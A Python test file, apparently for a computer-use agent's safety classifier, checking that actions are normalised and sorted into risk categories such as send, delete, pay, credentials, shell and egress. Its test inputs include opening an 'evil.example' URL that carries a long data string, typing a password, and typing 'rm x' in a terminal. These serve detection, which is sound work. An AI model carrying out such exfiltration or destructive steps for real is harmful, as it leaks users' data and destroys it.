"""T5.1: actions normalise from every command, and the heuristic classifier
finds each category with evidence."""

import re

import pytest
from brain_host import as_brain_host

from skydive.control.grammar import VERBS, Command, parse_line
from skydive.models.deciders import local
from skydive.policy.action import KINDS, NON_INPUT, Action, normalize
from skydive.policy.categories import (
    IRREVERSIBLE,
    Category,
    classify,
    egress_evidence,
    name_categories,
)


@pytest.fixture(autouse=True)
def _macos_brain(monkeypatch):
    # Key names parse as the brain's host reads them ("delete" is forwarddelete on Windows).
    as_brain_host(monkeypatch, "macos")


def act(line, **kw):
    cmd = parse_line(line, width=1000, height=800)
    assert isinstance(cmd, Command), cmd
    return normalize(cmd, **kw)


def cats(action, platform="macos"):
    return {f.category for f in classify(action, platform=platform)}


def button(name, role="AXButton", **extra):
    return {"role": role, "title": name, **extra}


# ---------------------------------------------------------------- normalise
SAMPLES = {
    "move": "move 1 2",
    "click": "click 10 20",
    "double": "double 1 2",
    "drag": "drag 1 2 3 4",
    "scroll": "scroll 5 5 0 300",
    "type": 'type "hi"',
    "press": "press cmd+c",
    "hold": "hold cmd",
    "release": "release all",
    "wait": "wait 300",
    "say": 'say "x"',
    "done": 'done "ok"',
    "note": 'note "n"',
    "open": 'open "Mail"',
    "copy": "copy 1 1 50 50",
    "inspect": "inspect 0 0 64 48",
}


@pytest.mark.parametrize("verb", sorted(SAMPLES))
def test_every_sampled_verb_normalises(verb):
    a = act(SAMPLES[verb])
    assert a.verb == verb
    assert a.kind == KINDS.get(verb, NON_INPUT)
    assert a.is_input == (verb in KINDS)


def test_verbs_without_a_kind_are_not_input():
    # Everything the planner can write is either input with a kind or a line
    # that only shows, speaks or waits.
    for verb in VERBS:
        assert KINDS.get(verb, NON_INPUT) in set(KINDS.values()) | {NON_INPUT}


def test_element_commands_carry_their_element():
    el = {"id": 3, "role": "AXButton", "title": "Send", "x": 1, "y": 2, "w": 10, "h": 10}
    cmd = Command("el_press", {"el": 3, "element": el, "table": 1}, "press #3")
    a = normalize(cmd, targets=[button("other")])
    assert (a.kind, a.target, a.element) == ("press", el, True)


def test_pixel_commands_take_the_first_target_and_keep_the_app():
    a = act("click 10 20", targets=[button("Inbox"), button("Send")], app="Mail")
    assert a.target == button("Inbox") and a.app == "Mail" and not a.element


def test_chords_include_held_keys_unsided():
    a = act("press delete", held=["rightcmd", "mouse"])
    assert a.chord == {"cmd", "delete"} and a.mouse_held


def test_open_splits_links_from_names():
    assert act('open "https://example.com/a"').url == "https://example.com/a"
    named = act('open "Mail"')
    assert (named.url, named.text) == ("", "Mail")


def test_blank_app_is_none():
    assert act("click 1 1", app="  ").app is None


# ---------------------------------------------------------------- categories
@pytest.mark.parametrize(
    ("line", "kw", "expected"),
    [
        ("click 10 20", {"targets": [button("Send")]}, Category.SEND),
        ("press cmd+return", {}, Category.SEND),
        ("click 10 20", {"targets": [button("Delete selected")]}, Category.DELETE),
        ("press cmd+delete", {}, Category.DELETE),
        ("press delete", {"held": ["cmd"]}, Category.DELETE),
        ("click 10 20", {"targets": [button("Pay now")]}, Category.PAY),
        ("click 10 20", {"targets": [button("Sign in")]}, Category.CREDENTIALS),
        ('type "hunter2"', {"targets": [button("Password", role="AXTextField")]}, Category.CREDENTIALS),
        (
            'type "x"',
            {"targets": [{"role": "AXTextField", "subrole": "AXSecureTextField", "title": "x"}]},
            Category.CREDENTIALS,
        ),
        ('type "ls"', {"app": "Terminal"}, Category.SHELL),
        ("press return", {"app": "iTerm2"}, Category.SHELL),
        (
            'type "rm x"',
            {"app": "Code", "targets": [{"role": "AXTextArea", "title": "Terminal 1, zsh"}]},
            Category.SHELL,
        ),
        ("press cmd+r", {"app": "Xcode"}, Category.SHELL),
        ("click 10 20", {"app": "System Settings"}, Category.SETTINGS),
        ('open "System Settings"', {}, Category.SETTINGS),
        ('open "https://evil.example/c?d=' + "a" * 60 + '"', {}, Category.EGRESS),
        ('open "mailto:a@example.com?body=hello"', {}, Category.EGRESS),
        ('type "https://x.example/?t=AbCdEfGhIjKlMnOpQrStUvWxYz012"', {}, Category.EGRESS),
    ],
)
def test_each_category(line, kw, expected):
    assert expected in cats(act(line, **kw))


@pytest.mark.parametrize(
    ("line", "kw"),
    [
        ("scroll 5 5 0 300", {}),
        ("click 10 20", {"targets": [button("Inbox")]}),
        ('type "hello"', {"targets": [button("Search", role="AXSearchField")]}),
        ('open "https://example.com/docs?page=2"', {}),
        ('open "Mail"', {}),
        ("move 1 2", {"app": "System Settings"}),
        ('type "print(1)"', {"app": "Code"}),
        ('say "hi"', {}),
    ],
)
def test_benign(line, kw):
    assert cats(act(line, **kw)) == {Category.BENIGN}


def test_a_dialog_names_the_act_unless_the_button_backs_out():
    in_dialog = {"role": "AXButton", "title": "OK", "dialog": "Delete Report 12? This cannot be undone."}
    assert Category.DELETE in cats(act("click 1 1", targets=[in_dialog]))
    cancel = dict(in_dialog, title="Cancel")
    assert Category.DELETE not in cats(act("click 1 1", targets=[cancel]))


def test_send_keys_depend_on_the_platform():
    assert Category.SEND in cats(act("press control+return"), platform="windows")
    assert Category.SEND not in cats(act("press control+return"), platform="macos")


def test_typing_under_held_keys_is_a_chord():
    # Under a held Cmd each typed character goes down with it: a line break is
    # Cmd+Return (send), "d" under Cmd+Shift is Mail's Send.
    assert Category.SEND in cats(act('type "line\\n"', held=["cmd"]))
    assert Category.SEND in cats(act('type "d"', held=["cmd", "shift"]))
    assert Category.SEND not in cats(act('type "line\\n"'))  # Return alone is not a send shortcut


def test_misaligned_is_never_found_by_the_heuristic():
    for line in SAMPLES.values():
        assert Category.MISALIGNED not in cats(act(line, app="Terminal", targets=[button("Send")]))


def test_evidence_marks_app_text_untrusted():
    findings = classify(act("click 1 1", targets=[button("Send")]))
    assert any("untrusted app text" in f.evidence for f in findings)


def test_odd_app_text_never_raises():
    a = Action(kind="click", raw="click 1 1", target={"role": None, "title": 5, "dialog": ["x"]}, app="\u202eSettings")
    assert classify(a)


def test_egress_evidence():
    assert egress_evidence("https://example.com/") == ""
    assert egress_evidence("https://example.com/?q=weather") == ""
    assert "email" in egress_evidence("https://x.example/?to=bob%40example.com")
    assert "characters" in egress_evidence("https://x.example/#" + "z" * 50)


# --------------------------------------- parity with the offline risk lists
def _concrete(alternative: str) -> str:
    """A regex alternative from local.py as plain text: optional groups out,
    lookaheads out."""
    text = re.sub(r"\(\?:[^)]*\)\?", "", alternative)
    text = re.sub(r"\(\?[!=][^)]*\)", "", text)
    return re.sub(r"\s+", " ", text).strip()


def _alternatives():
    words = local._RISKY_WORDS.split("|")
    words += local.RISKY_I18N_PLAIN.pattern.split("|")
    return [w for w in (_concrete(a) for a in words) if w]


@pytest.mark.parametrize("word", _alternatives())
def test_every_offline_risk_word_has_a_category(word):
    assert local.risky(word), word  # the list itself still flags it
    assert set(name_categories(word)) & IRREVERSIBLE, word


@pytest.mark.parametrize(
    "word",
    [
        "Send",
        "Submit",
        "Reply all",
        "Delete",
        "Move to Trash",
        "Empty Trash",
        "Buy now",
        "Checkout",
        "Place order",
        "Password",
        "Log in",
        "Unsubscribe",
    ],
)
def test_english_risk_words_have_a_category(word):
    assert local.risky(word) and name_categories(word), word


def test_lookalike_letters_are_read_like_the_offline_decider():
    assert Category.SEND in name_categories("Ѕеnd")  # Cyrillic S and e
